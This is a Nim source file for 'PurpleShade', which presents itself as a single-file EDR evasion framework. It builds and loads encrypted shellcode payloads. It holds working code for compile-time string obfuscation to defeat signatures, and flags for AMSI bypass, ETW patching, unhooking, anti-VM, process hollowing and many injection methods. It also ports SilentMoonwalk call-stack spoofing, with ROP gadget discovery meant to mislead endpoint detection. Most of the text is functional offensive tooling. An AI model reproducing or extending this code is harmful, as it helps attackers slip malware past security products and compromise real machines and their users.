##[
  PurpleShade - Single-File EDR Evasion Framework

  ONE file that acts as:
  1. Builder tool (default) - Creates payloads
  2. Payload loader (when compiled with -d:LOADER)

  Usage as Builder:
    nim c -d:release purpleshade_single.nim
    ./purpleshade build -i shellcode.bin -o payload.exe --domain CORP

  Usage as Loader:
    (Generated automatically by builder)

  Features (all optional via compile-time flags):
  - Indirect syscalls (Hell's Gate + Halo's Gate)
  - AMSI bypass
  - ETW patching
  - NTDLL unhooking
  - API hammering
  - Anti-debug
  - Anti-VM
  - Guardrails (enabled when --domain/--username/--hostname set)
  - Kill dates
]##

import winim/lean
import std/[base64, strformat, strutils, os, times, random, tables, osproc, parseutils]

# Import crypto (needed for both loader and builder)
import nimcrypto

##[
  String Encryption - Compile-time string obfuscation

  When enabled, ALL string literals are XOR-encrypted at compile time
  and decrypted at runtime. Uses Nim term-rewriting macro for automatic
  interception — no manual wrapping needed.

  Conditional: Only compiled when -d:stringEncrypt is passed.
  Uses defined(stringEncrypt) directly instead of USE_STRING_ENCRYPTION
  because this module MUST be included before core/constants.nim.
]##

when defined(stringEncrypt):
  import macros, hashes

  type
    estring = distinct string

  proc thisisStrange(s: estring, key: int): string {.noinline.} =
    var k = key
    result = string(s)
    for i in 0 ..< result.len:
      for f in [0, 8, 16, 24]:
        result[i] = chr(uint8(result[i]) xor uint8((k shr f) and 0xEE))
      k = k +% 1

  var encodedCounter {.compileTime.} = hash(CompileTime & CompileDate) and 0x7FFFFFEE

  macro encrypt*{s}(s: string{lit}): untyped =
    # Guard against non-literal AST nodes (.emit pragmas can produce nnkArgList)
    if s.kind != nnkStrLit:
      return s
    let strVal = $s
    # Skip strings <= 2 chars: not signaturable, and strformat uses short
    # literals ("X", "0x", etc.) as static[string] format specifiers that
    # break if converted to runtime expressions
    if strVal.len <= 2:
      return s
    # Skip strformat specifiers (static[string]) like "08x", "016x", "02x", ".2f"
    # These are short strings ending with a format type char
    if strVal.len <= 6:
      let lastCh = strVal[strVal.len - 1]
      if lastCh == 'x' or lastCh == 'X' or lastCh == 'd' or lastCh == 'f' or
         lastCh == 'e' or lastCh == 'E' or lastCh == 'g' or lastCh == 'G' or
         lastCh == 'b' or lastCh == 'o' or lastCh == 's':
        # Verify all preceding chars are format-spec chars (digits, ., #, 0, +, -, <, >, ^)
        var isFormatSpec = true
        for i in 0 ..< strVal.len - 1:
          let c = strVal[i]
          if not (c >= '0' and c <= '9' or c == '.' or c == '#' or
                  c == '+' or c == '-' or c == '<' or c == '>' or c == '^'):
            isFormatSpec = false
            break
        if isFormatSpec:
          return s
    # Skip C/ASM code used in {.emit:} pragmas — encrypting these produces
    # invalid C that breaks compilation.
    # IMPORTANT: Only use char comparisons here, NOT string literals,
    # because string literals in this macro body would trigger recursion.
    if '\n' in strVal:                 # Multi-line C code blocks
      return s
    if strVal[0] == '_' and strVal[1] == '_':  # __asm__, __volatile__, __cpuid
      return s
    if strVal[0] == '#':               # #ifdef, #endif preprocessor
      return s
    if strVal.len >= 5 and strVal[0] == 'g' and strVal[1] == 'o' and
       strVal[2] == 't' and strVal[3] == 'o' and strVal[4] == ' ':  # goto labels
      return s
    var encodedStr = thisisStrange(estring(strVal), encodedCounter)
    template genStuff(str, counter: untyped): untyped =
      {.noRewrite.}:
        thisisStrange(estring(`str`), `counter`)
    result = getAst(genStuff(encodedStr, encodedCounter))
    encodedCounter = (encodedCounter *% 16777619) and 0x7FFFFFEE


#═══════════════════════════════════════════════════════════════
# EMBEDDED PAYLOAD DATA (Injected by builder)
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  # These constants are injected by the builder
  # const EMBEDDED_SHELLCODE = "base64_aes_encrypted_data"
  # const EMBEDDED_KEY = [0x00'u8, ...]  # 32 bytes
  # const EMBEDDED_IV = [0x00'u8, ...]   # 16 bytes
  # const TARGET_DOMAIN = ""
  # const TARGET_USERNAME = ""
  # const TARGET_HOSTNAME = ""
  # const KILL_DATE = ""
  # const EXECUTION_DELAY = 0
  # const WATERMARK = ""

  # Placeholder - will be replaced by builder
  const EMBEDDED_SHELLCODE {.strdefine.} = ""
  const EMBEDDED_KEY_STR {.strdefine.} = ""
  const EMBEDDED_IV_STR {.strdefine.} = ""
  const TARGET_DOMAIN {.strdefine.} = ""
  const TARGET_USERNAME {.strdefine.} = ""
  const TARGET_HOSTNAME {.strdefine.} = ""
  const KILL_DATE {.strdefine.} = ""
  const EXECUTION_DELAY {.intdefine.} = 0
  const WATERMARK {.strdefine.} = "PURPLESHADE"
  const CARO_SLEEP_MS {.intdefine.} = 10000  # Caro-Kann decryptor sleep time
  const CALLBACK_CHAIN_DELAY {.intdefine.} = 0  # Total delay across all callbacks in ms (divided by 14)
  const SPAWN_PROCESS_PATH {.strdefine.} = ""   # Spawn new process and inject (full path)
  const INJECT_PROCESS_NAME {.strdefine.} = ""  # Inject into existing process (name only)
  const HOLLOW_TARGET_PATH {.strdefine.} = ""   # Process hollowing target (default: svchost.exe)
  const MODULE_STOMP_DLL {.strdefine.} = ""     # Module stomping DLL (default: C:\Windows\System32\combase.dll)
  const RWX_TARGET_PROCESS {.strdefine.} = "OneDrive.exe"  # RWX hunting target (default: OneDrive.exe)
  const PPID_PARENT_NAME {.strdefine.} = ""  # Parent process name for PPID spoofing (empty = disabled)



#═══════════════════════════════════════════════════════════════
# COMPILE-TIME FEATURE FLAGS
#═══════════════════════════════════════════════════════════════

const
  # Evasion features (opt-in with specific flags)
  USE_AMSI_BYPASS = defined(amsiPatch)        # --amsi-patch to enable
  USE_ETW_BYPASS = defined(etwPatch)          # --etw-patch to enable (EtwEventWrite)
  USE_ETW_FULL_PATCH = defined(etwFullPatch)  # --etw-full-patch to enable (EtwEventWriteFull)
  USE_ETW_TI_DISABLE = defined(etwTiDisable)  # --etw-ti-disable to enable (Threat Intelligence provider)
  USE_TRACE_BLIND = defined(traceBlind)       # --trace-blind to enable (Stop trace sessions)
  USE_UNHOOKING = defined(unhook)             # --unhook to enable
  USE_API_HAMMER = defined(apiHammer)         # --api-hammer to enable
  USE_ANTI_DEBUG = defined(antiDebug)         # --anti-debug to enable
  USE_ANTI_VM = defined(antiVM)               # --anti-vm to enable
  USE_GUARDRAILS = defined(useGuardrails)     # Enabled when domain/user/host set
  USE_KILL_DATE = defined(useKillDate)        # Enabled when kill date set

  # Syscall modes (opt-in with --direct-syscalls or --indirect-syscalls)
  USE_DIRECT_SYSCALLS = defined(useDirect)      # Direct syscalls (Hell's Gate)
  USE_INDIRECT_SYSCALLS = defined(useIndirect)  # Indirect syscalls (Halo's Gate)
  USE_STACK_SPOOF = defined(stackSpoof)         # SilentMoonwalk stack spoofing
  USE_HWBP_SYSCALLS = defined(useHwbp)           # Hardware breakpoint syscalls (no syscall instruction in code)

  # IAT Hashing (opt-in with --iat-hashing)
  USE_IAT_HASHING = defined(iatHashing)         # Runtime API hashing for clean IAT

  # Memory scan evasion (opt-in with --caro-kann or --caro-inline)
  USE_CARO_KANN = defined(caroKann)             # Caro-Kann memory scan evasion (static stub)
  USE_CARO_INLINE = defined(caroInline)         # Inline Nim-based Caro-Kann with XOR32 encryption (module stomping compatible)

  # RWX hunting injection (opt-in with --rwx-hunt)
  USE_RWX_HUNT = defined(rwxHunt)               # RWX hunting - inject into existing RWX memory

  # CoE wrapper (opt-in with --coe-wrapper)
  USE_COE_WRAPPER = defined(coeWrapper)         # Continuation of Execution wrapper (prevents return crashes)

  # Shellcode encryption modes (mutually exclusive - only one can be active)
  USE_AES_ENCRYPT = defined(aesEncrypt)         # AES-256-CTR encryption
  USE_RC4_ENCRYPT = defined(rc4Encrypt)         # RC4 stream cipher
  USE_XOR_ENCRYPT = defined(xorEncrypt)         # Simple XOR encryption
  USE_WORD_ENCODING = defined(wordEncoding)     # English word array encoding
  # If none specified, shellcode is embedded as plain binary

  # String obfuscation (opt-in with --string-encrypt)
  USE_STRING_ENCRYPTION = defined(stringEncrypt)  # Compile-time string encryption

  # Execution methods (opt-in with specific flags)
  USE_ENUM_MONITORS = defined(enumMonitors)           # EnumDisplayMonitors callback
  USE_ENUM_FONTS = defined(enumFonts)                 # EnumFontFamilies callback
  USE_ENUM_LOCALES = defined(enumLocales)             # EnumSystemLocales callback
  USE_ENUM_CHILD_WINDOWS = defined(enumChildWindows)  # EnumChildWindows callback
  USE_ENUM_UI_LANGUAGES = defined(enumUILanguages)    # EnumUILanguagesW callback
  USE_TIMER_CALLBACK = defined(timerCallback)         # CreateTimerQueueTimer callback (no CreateThread)
  USE_WIPE_HEADERS = defined(wipeHeaders)             # Zero PE headers post-load
  USE_SELF_DELETE = defined(selfDelete)               # Self-delete from disk via ADS rename
  USE_CALLBACK_CHAIN = defined(callbackChain)         # 14-level deep callback chain execution
  USE_TAIL_CALL_CHAIN = defined(tailCallChain)   # Tail-call chain with x64 ASM callstack spoofing
  USE_THREAD_HIJACK = defined(threadHijack)       # Waiting Thread Hijacking
  USE_PROCESS_HOLLOWING = defined(processHollowing) # Process Hollowing injection
  USE_MODULE_STOMPING = defined(moduleStomp)      # Module Stomping (self-injection)
  USE_FIBERS = defined(useFibers)                 # Windows Fibers execution (user-mode only)
  USE_FIBERS_MANUAL = defined(useFibersManual)    # Manual fibers (stack pivot, no WinAPI)
  USE_EXCEPTION_DISPATCHER = defined(useExceptionDispatcher) # Early exception handler bypass (KiUserExceptionDispatcher)
  USE_THREADLESS = defined(useThreadless)         # Threadless injection (hook export + wait for trigger)
  USE_POOL_PARTY_WAIT = defined(poolPartyWait)    # Pool Party TP_WAIT injection (IoCompletion + Thread Pool)
  USE_WORKER_FACTORY = defined(workerFactory)     # Worker Factory injection (9.7/10 stealth - hijacks thread pool)
  USE_TP_TIMER = defined(tpTimer)                 # TP_TIMER injection (9/10 stealth - thread pool timer callbacks)
  USE_EARLY_CASCADE = defined(earlyCascade)       # Early Cascade (Shim Engine callback hijack)
  USE_TRANSACTED_HOLLOWING = defined(transactedHollowing) # Transacted Hollowing (NTFS transaction section mapping)
  USE_THREAD_NAME_CALLING = defined(threadNameCalling)    # Thread Name-Calling (thread naming write primitive)
  USE_EARLY_BIRD = defined(earlyBird)             # Early Bird APC (pre-EDR APC queue on suspended thread)
  USE_EXIT_RTL = defined(exitRtl)                 # Brute Ratel RtlExitUserThread-compatible loader tail



#═══════════════════════════════════════════════════════════════
# PROCESS HOLLOWING (for --process-hollowing)
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_PROCESS_HOLLOWING or USE_TRANSACTED_HOLLOWING:
    # PROCESS_BASIC_INFORMATION - for NtQueryInformationProcess
    type
      PROCESS_BASIC_INFORMATION* {.pure, final.} = object
        Reserved1*: PVOID
        PebBaseAddress*: PVOID
        Reserved2*: array[2, PVOID]
        UniqueProcessId*: ULONG_PTR
        Reserved3*: PVOID

    # WinAPI function pointer type for NtQueryInformationProcess (from ntdll.dll)
    type
      TNtQueryInformationProcess = proc(
        ProcessHandle: HANDLE,
        ProcessInformationClass: ULONG,
        ProcessInformation: PVOID,
        ProcessInformationLength: ULONG,
        ReturnLength: PULONG
      ): NTSTATUS {.stdcall.}

#═══════════════════════════════════════════════════════════════
# WAITING THREAD HIJACKING (for --thread-hijack)
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_THREAD_HIJACK:
    # Thread state constants
    const
      Waiting*: ULONG = 5      # Thread state: waiting
      WrQueue*: ULONG = 15     # Wait reason: waiting on KQUEUE object (WrQueue)

    # SYSTEM_THREAD_INFORMATION - describes a single thread
    type
      SYSTEM_THREAD_INFORMATION* {.pure, final.} = object
        KernelTime*: LARGE_INTEGER
        UserTime*: LARGE_INTEGER
        CreateTime*: LARGE_INTEGER
        WaitTime*: ULONG
        StartAddress*: PVOID
        ClientId*: CLIENT_ID
        Priority*: KPRIORITY
        BasePriority*: LONG
        ContextSwitches*: ULONG
        ThreadState*: ULONG       # 5 = Waiting
        WaitReason*: ULONG        # 5 = WrQueue (KQUEUE)

    # SYSTEM_PROCESS_INFORMATION - describes a process and its threads
    type
      SYSTEM_PROCESS_INFORMATION* {.pure, final.} = object
        NextEntryOffset*: ULONG
        NumberOfThreads*: ULONG
        WorkingSetPrivateSize*: LARGE_INTEGER
        HardFaultCount*: ULONG
        NumberOfThreadsHighWatermark*: ULONG
        CycleTime*: ULONGLONG
        CreateTime*: LARGE_INTEGER
        UserTime*: LARGE_INTEGER
        KernelTime*: LARGE_INTEGER
        ImageName*: UNICODE_STRING
        BasePriority*: KPRIORITY
        UniqueProcessId*: HANDLE
        InheritedFromUniqueProcessId*: HANDLE
        HandleCount*: ULONG
        SessionId*: ULONG
        UniqueProcessKey*: ULONG_PTR
        PeakVirtualSize*: SIZE_T
        VirtualSize*: SIZE_T
        PageFaultCount*: ULONG
        PeakWorkingSetSize*: SIZE_T
        WorkingSetSize*: SIZE_T
        QuotaPeakPagedPoolUsage*: SIZE_T
        QuotaPagedPoolUsage*: SIZE_T
        QuotaPeakNonPagedPoolUsage*: SIZE_T
        QuotaNonPagedPoolUsage*: SIZE_T
        PagefileUsage*: SIZE_T
        PeakPagefileUsage*: SIZE_T
        PrivatePageCount*: SIZE_T
        ReadOperationCount*: LARGE_INTEGER
        WriteOperationCount*: LARGE_INTEGER
        OtherOperationCount*: LARGE_INTEGER
        ReadTransferCount*: LARGE_INTEGER
        WriteTransferCount*: LARGE_INTEGER
        OtherTransferCount*: LARGE_INTEGER
        Threads*: array[1, SYSTEM_THREAD_INFORMATION]  # Variable-length array



## SilentMoonwalk Implementation - ROP Gadget-based Call Stack Spoofing
## Port of https://github.com/klezVirus/SilentMoonwalk
##
## This technique uses ROP gadgets to desynchronize real execution flow from
## the call stack unwinding path that EDRs and debuggers follow.
##
## ONE-TIME SETUP, 0ms runtime overhead per syscall

# Imports are OUTSIDE the when block so they're available at module scope
import winim/lean
import strformat
import strutils

when USE_STACK_SPOOF:
  # ============================================================================
  # Type Definitions
  # ============================================================================

  type
    IMAGE_RUNTIME_FUNCTION_ENTRY* {.bycopy, packed.} = object
      BeginAddress*: DWORD
      EndAddress*: DWORD
      UnwindData*: DWORD

    UNWIND_CODE* {.bycopy, packed.} = object
      codeOffset*: uint8
      unwindOpAndOpInfo*: uint8

    UNWIND_INFO* {.bycopy, packed.} = object
      versionAndFlags*: uint8
      sizeOfProlog*: uint8
      countOfCodes*: uint8
      frameRegisterAndOffset*: uint8
      unwindCode*: UncheckedArray[UNWIND_CODE]

    UNWIND_CODE_OPS* = enum
      UWOP_PUSH_NONVOL = 0
      UWOP_ALLOC_LARGE = 1
      UWOP_ALLOC_SMALL = 2
      UWOP_SET_FPREG = 3
      UWOP_SAVE_NONVOL = 4
      UWOP_SAVE_NONVOL_FAR = 5
      UWOP_SAVE_XMM128 = 8
      UWOP_SAVE_XMM128_FAR = 9
      UWOP_PUSH_MACHFRAME = 10

    GadgetInfo* = object
      functionPointer*: pointer      # Address of function to use in fake frame
      stackSize*: uint64              # Total stack frame size
      gadgetAddress*: pointer         # For JMP/ADD gadgets only
      frameOffset*: uint64            # Offset where RBP is pushed (for UWOP_PUSH_NONVOL)
      targetOffset*: uint64           # Random offset within function for diversity

    SPOOFER* = object
      # Kernel addresses
      kernelBaseAddress*: pointer
      kernelBaseAddressEnd*: pointer

      # Thread start addresses (required for full call stack)
      rtlUserThreadStartAddress*: pointer
      baseThreadInitThunkAddress*: pointer

      # Frame pointers (two legitimate frames from KERNELBASE.DLL)
      firstFrameFunctionPointer*: pointer
      secondFrameFunctionPointer*: pointer

      # ROP gadgets for desynchronization
      jmpRbxGadget*: pointer          # JMP [RBX] - desync real execution from unwinding
      addRspXGadget*: pointer         # ADD RSP, X - stack pivot gadget

      # Stack frame sizes
      firstFrameSize*: uint64
      firstFrameRandomOffset*: uint64
      secondFrameSize*: uint64
      secondFrameRandomOffset*: uint64

      jmpRbxGadgetFrameSize*: uint64
      addRspXGadgetFrameSize*: uint64

      # Thread start frame sizes
      rtlUserThreadStartFrameSize*: uint64
      baseThreadInitThunkFrameSize*: uint64

      # Frame metadata
      stackOffsetWhereRbpIsPushed*: uint64  # For UWOP_PUSH_NONVOL frame

      # Others
      jmpRbxGadgetRef*: pointer       # Reference to JMP [RBX] gadget address
      spoofFunctionPointer*: pointer
      returnAddress*: pointer

      # Function arguments (up to 8)
      nargs*: uint64
      arg01*: pointer
      arg02*: pointer
      arg03*: pointer
      arg04*: pointer
      arg05*: pointer
      arg06*: pointer
      arg07*: pointer
      arg08*: pointer

      # Syscall number (for NT syscalls, set EAX before syscall instruction)
      ssn*: DWORD
      ssnPad*: DWORD  # Padding for alignment

  # Global SPOOFER configuration (initialized once)
  var g_spoofer*: SPOOFER

  # ============================================================================
  # Constants
  # ============================================================================

  const
    JMP_RBX_PATTERN* = 0x23FF'u16      # 0xFF 0x23 (JMP [RBX])
    ADD_RSP_PATTERN* = 0xC48348'u32    # 0x48 0x83 0xC4 XX (ADD RSP, X)
    RET_OPCODE* = 0xC3'u8              # RET instruction

    RBP_OP_INFO* = 0x5                  # OpInfo for RBP in UWOP_PUSH_NONVOL

  # ============================================================================
  # Helper Functions
  # ============================================================================

  proc getUnwindOp(code: UNWIND_CODE): uint8 {.inline.} =
    ## Extract UnwindOp from packed byte
    return code.unwindOpAndOpInfo and 0x0F

  proc getOpInfo(code: UNWIND_CODE): uint8 {.inline.} =
    ## Extract OpInfo from packed byte
    return (code.unwindOpAndOpInfo shr 4) and 0x0F

  proc getVersion(info: ptr UNWIND_INFO): uint8 {.inline.} =
    ## Extract version from packed byte
    return info.versionAndFlags and 0x07

  proc getFlags(info: ptr UNWIND_INFO): uint8 {.inline.} =
    ## Extract flags from packed byte
    return (info.versionAndFlags shr 3) and 0x1F

  proc getFrameRegister(info: ptr UNWIND_INFO): uint8 {.inline.} =
    ## Extract frame register from packed byte
    return info.frameRegisterAndOffset and 0x0F

  proc getFrameOffset(info: ptr UNWIND_INFO): uint8 {.inline.} =
    ## Extract frame offset from packed byte
    return (info.frameRegisterAndOffset shr 4) and 0x0F

  when defined(STACK_SPOOF_DEBUG):
    proc dumpUnwindCode(code: UNWIND_CODE) =
      echo &"  CodeOffset: 0x{code.codeOffset:02X}, UnwindOp: {getUnwindOp(code)}, OpInfo: {getOpInfo(code)}"

  # ============================================================================
  # Runtime Function Table Access
  # ============================================================================

  proc getRuntimeFunctionTable(moduleBase: pointer, count: var uint32): ptr UncheckedArray[IMAGE_RUNTIME_FUNCTION_ENTRY] =
    ## Get the Runtime Function Table (.pdata section) from a module
    let dosHeader = cast[PIMAGE_DOS_HEADER](moduleBase)
    if dosHeader.e_magic != IMAGE_DOS_SIGNATURE:
      return nil

    let ntHeaders = cast[PIMAGE_NT_HEADERS](cast[ByteAddress](moduleBase) + dosHeader.e_lfanew)
    if ntHeaders.Signature != IMAGE_NT_SIGNATURE:
      return nil

    let exceptionDir = ntHeaders.OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXCEPTION]
    if exceptionDir.Size == 0:
      return nil

    count = uint32(exceptionDir.Size) div uint32(sizeof(IMAGE_RUNTIME_FUNCTION_ENTRY))
    result = cast[ptr UncheckedArray[IMAGE_RUNTIME_FUNCTION_ENTRY]](
      cast[ByteAddress](moduleBase) + exceptionDir.VirtualAddress
    )

  proc getUnwindInfo(moduleBase: pointer, rtFunc: IMAGE_RUNTIME_FUNCTION_ENTRY): ptr UNWIND_INFO =
    ## Get UNWIND_INFO structure for a runtime function
    result = cast[ptr UNWIND_INFO](
      cast[ByteAddress](moduleBase) + rtFunc.UnwindData
    )

  # ============================================================================
  # Stack Frame Size Calculation
  # ============================================================================

  proc calculateStackFrameSize(moduleBase: pointer, rtFunc: IMAGE_RUNTIME_FUNCTION_ENTRY): uint64 =
    ## Calculate total stack frame size by parsing UNWIND_INFO codes
    ## Port of GetStackFrameSize from SilentMoonwalk

    let unwindInfo = getUnwindInfo(moduleBase, rtFunc)
    if unwindInfo == nil:
      return 0

    var totalSize: uint64 = 0
    var i: int = 0

    while i < unwindInfo.countOfCodes.int:
      let code = unwindInfo.unwindCode[i]
      let op = getUnwindOp(code)
      let opInfo = getOpInfo(code)

      case op:
      of UWOP_PUSH_NONVOL.uint8:
        # Each push = 8 bytes
        totalSize += 8
        i += 1

      of UWOP_ALLOC_LARGE.uint8:
        if opInfo == 0:
          # Next slot contains allocation size / 8
          i += 1
          if i < unwindInfo.countOfCodes.int:
            totalSize += uint64(unwindInfo.unwindCode[i].codeOffset) * 8
        else:
          # Next two slots contain allocation size
          i += 1
          if i + 1 < unwindInfo.countOfCodes.int:
            let low = uint64(unwindInfo.unwindCode[i].codeOffset)
            let high = uint64(unwindInfo.unwindCode[i + 1].codeOffset)
            totalSize += (high shl 16) or low
          i += 1
        i += 1

      of UWOP_ALLOC_SMALL.uint8:
        # OpInfo * 8 + 8
        totalSize += uint64(opInfo) * 8 + 8
        i += 1

      of UWOP_SET_FPREG.uint8:
        # No stack allocation, just sets frame pointer
        i += 1

      of UWOP_SAVE_NONVOL.uint8, UWOP_SAVE_XMM128.uint8:
        # Skip the offset slot
        i += 2

      of UWOP_SAVE_NONVOL_FAR.uint8, UWOP_SAVE_XMM128_FAR.uint8:
        # Skip the two offset slots
        i += 3

      of UWOP_PUSH_MACHFRAME.uint8:
        if opInfo == 0:
          totalSize += 40
        else:
          totalSize += 48
        i += 1

      else:
        # Unknown opcode, skip
        i += 1

    return totalSize

  # ============================================================================
  # Gadget Discovery Functions
  # ============================================================================

  proc findPrologGadget*(moduleBase: pointer): GadgetInfo =
    ## Find a function with UWOP_SET_FPREG (sets frame pointer)
    ## This creates a legitimate-looking frame that EDRs trust
    ## Port of FindProlog from SilentMoonwalk (line 211)

    var rtCount: uint32 = 0
    let rtTable = getRuntimeFunctionTable(moduleBase, rtCount)
    if rtTable == nil:
      when defined(STACK_SPOOF_DEBUG):
        echo "[!] Failed to get runtime function table"
      return

    when defined(STACK_SPOOF_DEBUG):
      echo &"[*] Searching {rtCount} runtime functions for UWOP_SET_FPREG gadget..."

    var skip: uint32 = 0

    for i in 0..<rtCount:
      if skip > 0:
        skip -= 1
        continue

      let rtFunc = rtTable[i]
      let unwindInfo = getUnwindInfo(moduleBase, rtFunc)
      if unwindInfo == nil:
        continue

      # Look for UWOP_SET_FPREG in unwind codes
      var foundSetFpreg = false
      for j in 0..<unwindInfo.countOfCodes.int:
        let code = unwindInfo.unwindCode[j]
        if getUnwindOp(code) == UWOP_SET_FPREG.uint8:
          foundSetFpreg = true
          break

      if not foundSetFpreg:
        continue

      # Calculate stack frame size
      let frameSize = calculateStackFrameSize(moduleBase, rtFunc)
      if frameSize == 0 or frameSize > 0x500:
        continue

      # Found a suitable gadget!
      let funcAddr = cast[pointer](cast[ByteAddress](moduleBase) + rtFunc.BeginAddress)

      when defined(STACK_SPOOF_DEBUG):
        echo &"[+] Found UWOP_SET_FPREG gadget at offset 0x{rtFunc.BeginAddress:08X}, frame size: 0x{frameSize:X}"

      result.functionPointer = funcAddr
      result.stackSize = frameSize
      result.targetOffset = 0  # Can randomize later
      return

    when defined(STACK_SPOOF_DEBUG):
      echo "[!] No suitable UWOP_SET_FPREG gadget found"

  proc findPushRbpGadget*(moduleBase: pointer): GadgetInfo =
    ## Find a function with UWOP_PUSH_NONVOL for RBP
    ## This creates the second legitimate frame
    ## Port of FindPushRbp from SilentMoonwalk (line 249)

    var rtCount: uint32 = 0
    let rtTable = getRuntimeFunctionTable(moduleBase, rtCount)
    if rtTable == nil:
      when defined(STACK_SPOOF_DEBUG):
        echo "[!] Failed to get runtime function table"
      return

    when defined(STACK_SPOOF_DEBUG):
      echo &"[*] Searching {rtCount} runtime functions for UWOP_PUSH_NONVOL(RBP) gadget..."

    var skip: uint32 = 0

    for i in 0..<rtCount:
      if skip > 0:
        skip -= 1
        continue

      let rtFunc = rtTable[i]
      let unwindInfo = getUnwindInfo(moduleBase, rtFunc)
      if unwindInfo == nil:
        continue

      # Look for UWOP_PUSH_NONVOL with RBP (OpInfo = 5)
      var foundPushRbp = false
      var rbpPushIndex: int = -1

      for j in 0..<unwindInfo.countOfCodes.int:
        let code = unwindInfo.unwindCode[j]
        if getUnwindOp(code) == UWOP_PUSH_NONVOL.uint8 and getOpInfo(code) == RBP_OP_INFO:
          foundPushRbp = true
          rbpPushIndex = j
          break

      if not foundPushRbp:
        continue

      # Calculate stack frame size
      let frameSize = calculateStackFrameSize(moduleBase, rtFunc)
      if frameSize == 0 or frameSize > 0x500:
        continue

      # Calculate offset where RBP is pushed
      var offsetWhereRbpIsPushed: uint64 = 0
      for j in 0..<rbpPushIndex:
        let code = unwindInfo.unwindCode[j]
        let op = getUnwindOp(code)

        case op:
        of UWOP_PUSH_NONVOL.uint8:
          offsetWhereRbpIsPushed += 8
        of UWOP_ALLOC_SMALL.uint8:
          offsetWhereRbpIsPushed += uint64(getOpInfo(code)) * 8 + 8
        else:
          discard

      # Found a suitable gadget!
      let funcAddr = cast[pointer](cast[ByteAddress](moduleBase) + rtFunc.BeginAddress)

      when defined(STACK_SPOOF_DEBUG):
        echo &"[+] Found UWOP_PUSH_NONVOL(RBP) gadget at offset 0x{rtFunc.BeginAddress:08X}, frame size: 0x{frameSize:X}, RBP offset: 0x{offsetWhereRbpIsPushed:X}"

      result.functionPointer = funcAddr
      result.stackSize = frameSize
      result.frameOffset = offsetWhereRbpIsPushed
      result.targetOffset = 0  # Can randomize later
      return

    when defined(STACK_SPOOF_DEBUG):
      echo "[!] No suitable UWOP_PUSH_NONVOL(RBP) gadget found"

  proc findJmpRbxGadget*(moduleBase: pointer): GadgetInfo =
    ## Find JMP [RBX] gadget - the KEY desynchronization gadget
    ## This causes real execution to jump while unwinding follows fake path
    ## Port of FindGadget (JMP_RBX) from SilentMoonwalk (line 290)

    var rtCount: uint32 = 0
    let rtTable = getRuntimeFunctionTable(moduleBase, rtCount)
    if rtTable == nil:
      when defined(STACK_SPOOF_DEBUG):
        echo "[!] Failed to get runtime function table"
      return

    when defined(STACK_SPOOF_DEBUG):
      echo &"[*] Searching {rtCount} runtime functions for JMP [RBX] gadget (0xFF 0x23)..."

    for i in 0..<rtCount:
      let rtFunc = rtTable[i]
      let funcStart = cast[ByteAddress](moduleBase) + rtFunc.BeginAddress
      let funcEnd = cast[ByteAddress](moduleBase) + rtFunc.EndAddress

      # Search for JMP [RBX] pattern: 0xFF 0x23
      var currentAddr = funcStart
      while currentAddr < funcEnd - 1:
        let pattern = cast[ptr uint16](currentAddr)[]
        if pattern == JMP_RBX_PATTERN:
          # Found it! Now get its frame size
          let frameSize = calculateStackFrameSize(moduleBase, rtFunc)

          when defined(STACK_SPOOF_DEBUG):
            echo &"[+] Found JMP [RBX] gadget at offset 0x{currentAddr - cast[ByteAddress](moduleBase):08X}, frame size: 0x{frameSize:X}"

          result.gadgetAddress = cast[pointer](currentAddr)
          result.functionPointer = cast[pointer](funcStart)
          result.stackSize = frameSize
          return
        currentAddr += 1

    when defined(STACK_SPOOF_DEBUG):
      echo "[!] No JMP [RBX] gadget found"

  proc findStackPivotGadget*(moduleBase: pointer): GadgetInfo =
    ## Find ADD RSP, X gadget for stack pivoting
    ## This is used to adjust stack pointer during spoofing
    ## Port of FindGadget (ADD_RSP_X) from SilentMoonwalk (line 290)

    var rtCount: uint32 = 0
    let rtTable = getRuntimeFunctionTable(moduleBase, rtCount)
    if rtTable == nil:
      when defined(STACK_SPOOF_DEBUG):
        echo "[!] Failed to get runtime function table"
      return

    when defined(STACK_SPOOF_DEBUG):
      echo &"[*] Searching {rtCount} runtime functions for ADD RSP, X gadget (0x48 0x83 0xC4 XX)..."

    for i in 0..<rtCount:
      let rtFunc = rtTable[i]
      let funcStart = cast[ByteAddress](moduleBase) + rtFunc.BeginAddress
      let funcEnd = cast[ByteAddress](moduleBase) + rtFunc.EndAddress

      # Search for ADD RSP pattern: 0x48 0x83 0xC4 XX followed by RET (0xC3)
      # The ROP chain REQUIRES a RET after ADD RSP to pop our planted JmpRbxGadget
      var currentAddr = funcStart
      while currentAddr < funcEnd - 4:  # Need 5 bytes: 4 for ADD RSP + 1 for RET
        let b1 = cast[ptr uint8](currentAddr)[]
        let b2 = cast[ptr uint8](currentAddr + 1)[]
        let b3 = cast[ptr uint8](currentAddr + 2)[]

        if b1 == 0x48 and b2 == 0x83 and b3 == 0xC4:
          # Found ADD RSP, X pattern - now check for RET
          let addValue = cast[ptr uint8](currentAddr + 3)[]
          let nextByte = cast[ptr uint8](currentAddr + 4)[]

          # CRITICAL: Must have RET (0xC3) after ADD RSP for ROP chain to work
          if nextByte != 0xC3:
            currentAddr += 1
            continue

          # Prefer larger stack pivots (>= 0x38 for our plant offset)
          # We need addValue >= 0x38 because we plant JmpRbxGadget at [RSP+addValue]
          if addValue >= 0x38:
            when defined(STACK_SPOOF_DEBUG):
              echo &"[+] Found ADD RSP, 0x{addValue:02X}; RET gadget at offset 0x{currentAddr - cast[ByteAddress](moduleBase):08X}"

            result.gadgetAddress = cast[pointer](currentAddr)
            result.functionPointer = cast[pointer](funcStart)
            # Store the actual ADD value, not frame size - this is what we need for ROP
            result.stackSize = uint64(addValue)
            return
        currentAddr += 1

    when defined(STACK_SPOOF_DEBUG):
      echo "[!] No suitable ADD RSP gadget found"

  # ============================================================================
  # Initialization
  # ============================================================================

  proc initStackMoonwalk*(): bool =
    ## Initialize SilentMoonwalk by discovering all required gadgets
    ## This is called ONCE at program startup
    ## Returns true if all gadgets were found successfully

    when defined(STACK_SPOOF_DEBUG):
      echo "\n[*] Initializing SilentMoonwalk call stack spoofing..."

    # Get KERNELBASE.DLL base address
    let kernelBase = GetModuleHandleA("kernelbase.dll")
    if kernelBase == 0:
      when defined(STACK_SPOOF_DEBUG):
        echo "[!] Failed to get KERNELBASE.DLL handle"
      return false

